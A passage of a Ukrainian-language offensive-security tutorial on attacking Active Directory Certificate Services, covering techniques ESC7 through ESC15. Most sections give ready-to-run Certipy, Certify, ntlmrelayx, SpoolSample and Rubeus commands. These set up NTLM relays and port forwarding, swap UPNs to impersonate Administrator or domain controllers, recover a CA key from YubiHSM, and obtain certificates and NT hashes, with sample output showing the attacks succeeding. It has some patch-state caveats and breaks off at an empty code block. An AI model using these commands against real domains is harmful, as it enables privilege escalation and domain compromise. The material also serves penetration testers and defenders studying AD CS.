Коротко кажучи, право *Manage Certificates* — раніше його вважали «менш потужною» частиною ESC7 — тепер можна використати для повного підвищення привілеїв або тривалого закріплення в системі, не змінюючи конфігурацію центру сертифікації та не потребуючи суворішого права *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Зловживання цим примітивом за допомогою Certify 2.0

1. **Надішліть запит на сертифікат, який залишиться *на розгляді*.** Цього можна досягти за допомогою шаблону, що вимагає схвалення керівника:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Додайте власне розширення до запиту, що очікує на розгляд** , скориставшись новою командою `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Якщо в шаблоні ще не визначено розширення Certificate Issuance Policies, наведене вище значення збережеться після видачі.

3. **Видайте сертифікат за запитом** (якщо ваша роль також має права на схвалення *Manage Certificates* ) або дочекайтеся схвалення оператором. Після видачі завантажте сертифікат:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Тепер виданий сертифікат містить шкідливий OID політики видачі, який можна використати в подальших атаках (наприклад, ESC13, підвищення привілеїв у домені тощо).

> ПРИМІТКА: ту саму атаку можна виконати за допомогою Certipy ≥ 4.7, використовуючи команду `ca` та параметр `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Ретрансляція NTLM на HTTP-кінцеві точки AD CS — ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Пояснення

> [!TIP]
> У середовищах, де **встановлено AD CS**, якщо є **вразлива вебкінцева точка реєстрації** і опубліковано принаймні один **шаблон сертифіката** , що дозволяє **реєстрацію комп’ютерів домену та автентифікацію клієнта** (наприклад, стандартний шаблон **`Machine`** ), будь-який комп’ютер з активною службою диспетчера друку може стати **жертвою зловмисника**!

AD CS підтримує кілька **методів реєстрації на основі HTTP** , доступних завдяки додатковим ролям сервера, які адміністратори можуть встановлювати. Ці інтерфейси реєстрації сертифікатів через HTTP вразливі до **атак ретрансляції NTLM**. Зловмисник із **скомпрометованої машини може видати себе за будь-який обліковий запис AD, який автентифікується через вхідний NTLM**. Видаючи себе за обліковий запис жертви, зловмисник може отримати доступ до цих вебінтерфейсів, щоб **запросити сертифікат автентифікації клієнта за допомогою шаблону сертифіката `User` або `Machine`**.

- **Вебінтерфейс реєстрації** (застарілий застосунок ASP, доступний за адресою `http://<caserver>/certsrv/`), за замовчуванням використовує лише HTTP, який не захищає від атак ретрансляції NTLM. Крім того, він явно дозволяє лише автентифікацію NTLM через HTTP-заголовок Authorization, що унеможливлює використання безпечніших методів автентифікації, як-от Kerberos.
- **Служба реєстрації сертифікатів** (CES), вебслужба **політик реєстрації сертифікатів** (CEP) і **служба реєстрації мережевих пристроїв** (NDES) за замовчуванням підтримують автентифікацію Negotiate через HTTP-заголовок Authorization. Автентифікація Negotiate **підтримує обидва протоколи** — Kerberos і **NTLM**, що дає зловмиснику змогу **понизити рівень автентифікації до NTLM** під час атак ретрансляції. Хоча ці вебслужби за замовчуванням використовують HTTPS, сам по собі HTTPS **не захищає від атак ретрансляції NTLM**. Захист HTTPS-служб від атак ретрансляції NTLM можливий лише за умови використання HTTPS разом із прив’язуванням до каналу. На жаль, AD CS не вмикає в IIS розширений захист автентифікації, необхідний для прив’язування до каналу.<sup>[[6]](#references)</sup>

Поширена **проблема** атак ретрансляції NTLM — це **короткий термін дії сеансів NTLM** і неможливість зловмисника взаємодіяти зі службами, які **вимагають підписування NTLM**.

Однак це обмеження можна подолати, скориставшись атакою ретрансляції NTLM, щоб отримати сертифікат користувача: тривалість сеансу визначається терміном дії сертифіката, а сам сертифікат можна використовувати зі службами, які **вимагають підписування NTLM**. Інструкції з використання викраденого сертифіката див. тут:


{{#ref}}
account-persistence.md
{{#endref}}

Ще одне обмеження атак ретрансляції NTLM полягає в тому, що **обліковий запис жертви має автентифікуватися на машині, контрольованій зловмисником**. Зловмисник може або зачекати, або спробувати **примусово викликати** цю автентифікацію:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Зловживання**

[**Certify**](https://github.com/GhostPack/Certify): команда `cas` перелічує **активні кінцеві точки AD CS через HTTP**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Властивість `msPKI-Enrollment-Servers` використовується корпоративними центрами сертифікації (CA) для зберігання кінцевих точок служби реєстрації сертифікатів (CES). Ці кінцеві точки можна розібрати й перелічити за допомогою інструмента **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Зловживання за допомогою Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Зловживання за допомогою [Certipy](https://github.com/ly4k/Certipy)

За замовчуванням Certipy надсилає запит на сертифікат на основі шаблону `Machine` або `User`, залежно від того, чи закінчується ім’я облікового запису, який ретранслюється, на `$`. Щоб указати інший шаблон, використовуйте параметр `-template`.

Щоб примусово викликати автентифікацію, можна скористатися технікою на кшталт [PetitPotam](https://github.com/ly4k/PetitPotam). Для контролерів домену потрібно вказати `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Розширення безпеки відсутнє — ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Пояснення

Значення **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) для **`msPKI-Enrollment-Flag`**, відоме як ESC9, виключає розширення SID `szOID_NTDS_CA_SECURITY_EXT` із сертифіката. Старі приклади ESC9 залежать від сумісної поведінки KDC (`StrongCertificateBindingEnforcement=1`) або окремого сценарію зі слабким зіставленням Schannel. Значення `1` — це **історичне налаштування сумісності**, а не поточне значення за замовчуванням: Microsoft повідомляє, що підтримку перевизначення KDC припинено з оновленням системи безпеки Windows від 9 вересня 2025 року. Перш ніж застосовувати старий сценарій, перевірте фактичний стан оновлення цільової системи та кінцеву точку автентифікації.<sup>[[7]](#references)</sup> Див. [рекомендації Microsoft щодо розгортання](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Умови, за яких налаштування цього прапорця набуває значення, включають:

- На старому сумісному KDC чинна політика прив’язування сертифікатів дозволяє зіставлення; або кінцева точка Schannel окремо вмикає зіставлення UPN за допомогою біта `0x4` параметра `CertificateMappingMethods`.
- Сертифікат позначено прапорцем `CT_FLAG_NO_SECURITY_EXTENSION` у параметрі `msPKI-Enrollment-Flag`.
- У сертифікаті зазначено будь-який EKU для автентифікації клієнта.
- Доступні дозволи `GenericWrite` для будь-якого облікового запису, щоб скомпрометувати інший.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Сценарій атаки

Припустімо, що `John@corp.local` має дозвіл `GenericWrite` для облікового запису `Jane@corp.local` і прагне скомпрометувати `Administrator@corp.local`. Шаблон сертифіката `ESC9`, на використання якого має дозвіл `Jane@corp.local`, налаштовано з прапорцем `CT_FLAG_NO_SECURITY_EXTENSION` у параметрі `msPKI-Enrollment-Flag`.

Спочатку отримують хеш `Jane` за допомогою Shadow Credentials завдяки дозволу `GenericWrite` облікового запису `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Потім значення `userPrincipalName` облікового запису `Jane` змінюють на `Administrator`, навмисно опустивши частину домену `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Ця зміна не порушує обмежень, оскільки `Administrator@corp.local` і далі відрізняється від значення `userPrincipalName` облікового запису `Administrator`.

Після цього для `Jane` запитують сертифікат за позначеним як вразливий шаблоном сертифіката `ESC9`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Зверніть увагу: у сертифікаті вказано `Administrator` як значення `userPrincipalName`, але немає «SID об’єкта».

Потім значення `userPrincipalName` облікового запису `Jane` повертають до початкового — `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Спроба автентифікації за допомогою виданого сертифіката тепер повертає NT-хеш `Administrator@corp.local`. Команда має містити `-domain <domain>`, оскільки в сертифікаті не вказано домен:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Слабкі зіставлення сертифікатів — ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Пояснення

У межах ESC10 часто обговорюють дві окремі політики зіставлення сертифікатів. Перевірте налаштування на кінцевій точці, яка фактично обробляє відповідну автентифікацію:

- Параметр Schannel `CertificateMappingMethods` у `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` керує зіставленням клієнтських сертифікатів TLS на сервері застосунку. Біт UPN — `0x4`; у системах з оновленнями значення за замовчуванням — `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` у розділі `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` історично керував сумісністю прив’язування сертифікатів Kerberos. Значення `1` не є надійним поточним значенням за замовчуванням, а Microsoft припинила підтримку цього перевизначення з оновленням безпеки Windows від 9 вересня 2025 року. Його стан сам по собі не описує зіставлення UPN у Schannel.<sup>[[7]](#references)</sup>

**Випадок 1**

Історично, коли застарілий KDC враховував `StrongCertificateBindingEnforcement=0`; перевірте рівень оновлень, оскільки це перевизначення більше не підтримується в сучасних системах із встановленими оновленнями.

**Випадок 2**

Коли для кінцевої точки клієнтського сертифіката Schannel увімкнено біт UPN (`0x4`) у параметрі `CertificateMappingMethods`. Це окремий параметр від примусового застосування суворого прив’язування KDC; для цього також потрібен сертифікат автентифікації клієнта, який можна отримати, і дієвий контроль над атрибутом зіставленого облікового запису.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Зловживання. Випадок 1

У застарілому розгортанні, де KDC досі враховує `StrongCertificateBindingEnforcement=0`, контроль над атрибутом `userPrincipalName` облікового запису може бути частиною шляху зі слабким зіставленням до іншого облікового запису. Необхідно окремо перевірити можливість отримання сертифіката, зіставлення, цільову ідентичність і успішну автентифікацію; сам по собі ACE `GenericWrite` або значення реєстру не підтверджує захоплення облікового запису.

Наприклад, маючи дозволи `GenericWrite` для `Jane@corp.local`, зловмисник прагне скомпрометувати `Administrator@corp.local`. Процедура повторює ESC9, даючи змогу використовувати будь-який шаблон сертифіката.

Спочатку отримують хеш `Jane` за допомогою Shadow Credentials, скориставшись дозволом `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Потім `userPrincipalName` `Jane` змінюють на `Administrator`, навмисно не вказуючи частину `@corp.local`, щоб уникнути порушення обмежень.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Після цього від імені `Jane` запитують сертифікат для автентифікації клієнта, використовуючи стандартний шаблон `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Потім `userPrincipalName` `Jane` повертають до початкового значення — `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Автентифікація за допомогою отриманого сертифіката дасть NT-хеш `Administrator@corp.local`; у команді потрібно вказати домен, оскільки сертифікат не містить відомостей про домен.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Зловживання. Випадок 2

Якщо `CertificateMappingMethods` містить прапорець біта `UPN` (`0x4`), обліковий запис A із дозволами `GenericWrite` може скомпрометувати будь-який обліковий запис B без властивості `userPrincipalName`, зокрема облікові записи комп’ютерів і вбудований адміністратор домену `Administrator`.

У цьому випадку мета — скомпрометувати `DC$@corp.local`. Спочатку отримують хеш `Jane` за допомогою Shadow Credentials, скориставшись дозволом `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Потім `userPrincipalName` `Jane` встановлюють у значення `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Від імені `Jane` запитують сертифікат для автентифікації клієнта, використовуючи стандартний шаблон `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Після цього процесу `userPrincipalName` `Jane` повертають до початкового значення.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Для автентифікації через Schannel використовують параметр Certipy `-ldap-shell`; успішна автентифікація підтверджується ідентифікатором `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

За допомогою оболонки LDAP команди на кшталт `set_rbcd` дають змогу здійснювати атаки з делегуванням з обмеженнями на основі ресурсів (RBCD), що потенційно може призвести до компрометації контролера домену.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Ця вразливість також поширюється на будь-який обліковий запис користувача без `userPrincipalName` або з таким, що не збігається з `sAMAccountName`. Основною ціллю є обліковий запис `Administrator@corp.local` через його підвищені привілеї LDAP і відсутність `userPrincipalName` за замовчуванням.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Ретрансляція NTLM до ICPR — ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Пояснення

Якщо на сервері CA не налаштовано `IF_ENFORCEENCRYPTICERTREQUEST`, можна здійснювати атаки ретрансляції NTLM через службу RPC без підпису. [Посилання тут](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

За допомогою `certipy` можна перевірити, чи вимкнено параметр `Enforce Encryption for Requests`; certipy виведе інформацію про вразливості `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Сценарій зловживання

Потрібно налаштувати сервер ретрансляції:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Примітка: для контролерів домену потрібно вказати `-template` у DomainController.

Або скористатися [форком impacket від sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Доступ до оболонки CA ADCS із YubiHSM — ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Пояснення

Адміністратори можуть налаштувати центр сертифікації для зберігання ключа на зовнішньому пристрої, наприклад «Yubico YubiHSM2».

Якщо USB-пристрій підключено до сервера CA через USB-порт або через сервер USB-пристроїв (якщо сервер CA є віртуальною машиною), для генерації та використання ключів у YubiHSM постачальнику сховища ключів потрібен ключ автентифікації (іноді його називають «паролем»).

Цей ключ/пароль зберігається в реєстрі у відкритому вигляді під `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Посилання [тут](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Сценарій зловживання

Якщо закритий ключ CA зберігається на фізичному USB-пристрої, після отримання доступу до оболонки ключ можна відновити.

Спочатку потрібно отримати сертифікат CA (він є відкритим), а потім:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Нарешті скористайтеся командою certutil `-sign`, щоб підробити довільний новий сертифікат за допомогою сертифіката CA та його закритого ключа.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Зловживання зв’язком групи OID — ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Пояснення

Атрибут `msPKI-Certificate-Policy` дає змогу додати політику видачі до шаблону сертифіката. Об’єкти `msPKI-Enterprise-Oid`, відповідальні за політики видачі, можна знайти в контексті іменування Configuration (CN=OID,CN=Public Key Services,CN=Services) контейнера PKI OID. Політику можна пов’язати з групою AD за допомогою атрибута `msDS-OIDToGroupLink` цього об’єкта. Це дає системі змогу авторизувати користувача, який пред’являє сертифікат, так, ніби він є членом цієї групи. [Посилання тут](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Іншими словами, якщо користувач має дозвіл на отримання сертифіката, пов’язаного з групою OID, він може успадкувати привілеї цієї групи.

Скористайтеся [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1), щоб знайти OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Сценарій зловживання

Щоб знайти дозвіл користувача, можна скористатися `certipy find` або `Certify.exe find /showAllPermissions`.

Якщо `John` має дозвіл на отримання `VulnerableTemplate`, користувач може успадкувати привілеї групи `VulnerableGroup`.

Для цього потрібно лише вказати шаблон — користувач отримає сертифікат із правами OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Зловживання явним зіставленням сертифікатів — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Пояснення

Опис у https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping надзвичайно докладний. Нижче наведено цитату з оригінального тексту.<sup>[[14]](#references)</sup>

ESC14 стосується вразливостей, що виникають через «слабке явне зіставлення сертифікатів», насамперед унаслідок неправильного використання або ненадійного налаштування атрибута `altSecurityIdentities` в облікових записах користувачів чи комп’ютерів Active Directory. Цей багатозначний атрибут дає змогу адміністраторам вручну пов’язувати сертифікати X.509 з обліковим записом AD для автентифікації. Якщо ці явні зіставлення налаштовано, вони можуть перевизначати стандартну логіку зіставлення сертифікатів, яка зазвичай спирається на UPN або DNS-імена в SAN сертифіката чи на SID, вбудований у розширення безпеки `szOID_NTDS_CA_SECURITY_EXT`.

«Слабке» зіставлення виникає, коли рядкове значення в атрибуті `altSecurityIdentities`, яке використовується для ідентифікації сертифіката, є надто загальним, його легко вгадати, воно спирається на неунікальні поля сертифіката або використовує компоненти сертифіката, які легко підробити. Якщо зловмисник може отримати або створити сертифікат, атрибути якого відповідають такому слабко визначеному явному зіставленню для привілейованого облікового запису, він може використати цей сертифікат, щоб автентифікуватися від імені цього облікового запису та видати себе за його власника.

Приклади потенційно слабких рядків зіставлення `altSecurityIdentities`:

- Зіставлення лише за загальним загальним іменем (CN) суб’єкта, наприклад `X509:<S>CN=SomeUser`. Зловмисник може отримати сертифікат із таким CN із менш захищеного джерела.
- Використання надто загальних розрізнювальних імен (DN) видавця або суб’єкта без додаткових уточнень, як-от конкретний серійний номер чи ідентифікатор ключа суб’єкта, наприклад `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Використання інших передбачуваних шаблонів або некриптографічних ідентифікаторів, яким може відповідати сертифікат, що його зловмисник може законно отримати або підробити (якщо він скомпрометував центр сертифікації чи знайшов вразливий шаблон, як-от в ESC1).

Атрибут `altSecurityIdentities` підтримує різні формати зіставлення, зокрема:

- `X509:<I>IssuerDN<S>SubjectDN` (зіставлення за повними DN видавця та суб’єкта)
- `X509:<SKI>SubjectKeyIdentifier` (зіставлення за значенням розширення Subject Key Identifier сертифіката)
- `X509:<SR>SerialNumberBackedByIssuerDN` (зіставлення за серійним номером, неявно уточненим DN видавця) — це нестандартний формат; зазвичай використовується `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (зіставлення за іменем RFC822, зазвичай адресою електронної пошти, із SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (зіставлення за хешем SHA1 від необробленого відкритого ключа сертифіката — загалом надійний спосіб)

Безпека цих зіставлень залежить від ідентифікаторів у зіставленні. Microsoft класифікує зіставлення на основі адрес електронної пошти або імен суб’єктів, зокрема `X509:<RFC822>`, як **слабкі**. У режимі повного примусового застосування сертифікат без надійного зіставлення відхиляється; оновлення системи безпеки Windows за вересень 2025 року вилучило можливість повернутися до режиму сумісності. Тому саме по собі слабке зіставлення не є надійним способом видати себе за іншу особу в поточних умовах. Перш ніж оцінювати сценарій зі слабким зіставленням, перевірте фактичний рівень оновлень контролера домену та його поведінку під час зіставлення сертифікатів. Доступ на запис до `altSecurityIdentities` — це окремий напрямок для перевірки: зловмисник із відповідним довіреним сертифікатом може додати явне **надійне** зіставлення, залежно від чинних дозволів і перевірки сертифіката. Див. [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) і [дослідження ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Збої автентифікації за допомогою сертифікатів також потребують діагностики: вимкнений обліковий запис цільового користувача або прострочений пароль можуть перешкодити входу, навіть якщо сам сертифікат залишається дійсним.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Сценарій зловживання

ESC14 націлений на **явні зіставлення сертифікатів** в Active Directory (AD), а саме на атрибут `altSecurityIdentities`. Якщо цей атрибут задано (навмисно або внаслідок неправильного налаштування), зловмисники можуть видавати себе за облікові записи, пред’являючи сертифікати, що відповідають зіставленню.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Сценарій A: зловмисник може записувати дані в `altSecurityIdentities`

 **Передумова**: зловмисник має дозволи на запис до атрибута `altSecurityIdentities` цільового облікового запису або дозвіл надати такі права у формі одного з наведених дозволів на об’єкт AD цільового облікового запису:  
- Запис властивості `altSecurityIdentities`  
- Запис властивості `Public-Information`  
- Запис властивості (усі)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Власник*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Сценарій B: у цільового облікового запису є слабке зіставлення X509RFC822 (електронна пошта)

- **Історична/умовна передумова**: у цільового облікового запису є слабке зіставлення X509RFC822 в `altSecurityIdentities`, зловмисник може змінювати атрибут `mail` користувача, який реєструється, і відповідний шаблон включає цю адресу електронної пошти в сертифікат для автентифікації клієнта без конфліктного прив’язування SID. Для автентифікації також потрібне середовище, яке й досі приймає слабке зіставлення; у режимі повного примусового застосування сертифікати, що мають лише слабке зіставлення, відхиляються. Сам по собі доступ на запис до атрибута `mail` — лише привід для подальшої перевірки.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Сценарій C: у цільового облікового запису є зіставлення X509IssuerSubject

- **Передумова**: у цільового облікового запису є слабке явне зіставлення X509IssuerSubject в `altSecurityIdentities`. Зловмисник може задати атрибут `cn` або `dNSHostName` для принципала-жертви так, щоб він відповідав темі зіставлення X509IssuerSubject цільового облікового запису. Після цього зловмисник може зареєструвати сертифікат від імені жертви й використати його для автентифікації як цільовий обліковий запис.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Сценарій D: у цільового облікового запису є зіставлення X509SubjectOnly

- **Передумова**: у цільового облікового запису є слабке явне зіставлення X509SubjectOnly в `altSecurityIdentities`. Зловмисник може встановити атрибут `cn` або `dNSHostName` облікового запису жертви так, щоб він відповідав суб’єкту зіставлення X509SubjectOnly цільового облікового запису. Після цього зловмисник може отримати сертифікат від імені жертви й використати його для автентифікації як цільовий обліковий запис.
### <span class="translation-source-anchor" id="concrete-operations"></span>конкретні операції
#### <span class="translation-source-anchor" id="scenario-a"></span>Сценарій A

Запросити сертифікат за шаблоном сертифіката `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Зберегти й перетворити сертифікат

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Автентифікуватися (за допомогою сертифіката)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Виконати очищення (необов’язково)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Докладніші методи атак для різних сценаріїв наведено тут: [техніка зловживання adcs-esc14](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu — політики застосунків (CVE-2024-49019) — ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Пояснення

У [оригінальному дослідженні ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) пояснюється, як політики застосунків, указані в запиті за шаблоном V1, можуть перевизначити налаштоване розширене призначення ключа на **непропатченому центрі сертифікації, що видає сертифікати**.<sup>[[15]](#references)</sup> Кандидат також має передбачати опублікований шаблон, доступний для реєстрації, який дозволяє потрібні властивості суб’єкта й запиту та не має обов’язкового схвалення чи вимоги підпису, що блокує видачу. Самих лише прав на реєстрацію недостатньо, щоб підтвердити можливість експлуатації. Використання агента запиту сертифікатів може додатково залежати від наявності відповідного другого шаблону й обмежень для агентів реєстрації; перш ніж стверджувати, що цей шлях доступний, перевірте стан виправлень центру сертифікації та результат видачі.

### <span class="translation-source-anchor" id="abuse-7"></span>Зловживання

Документація [Certipy з підвищення привілеїв](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) містить докладніші приклади використання.<sup>[[14]](#references)</sup>


Команда `find` у Certipy допомагає виявити шаблони V1, потенційно вразливі до ESC15, якщо центр сертифікації не має виправлень.

```bash
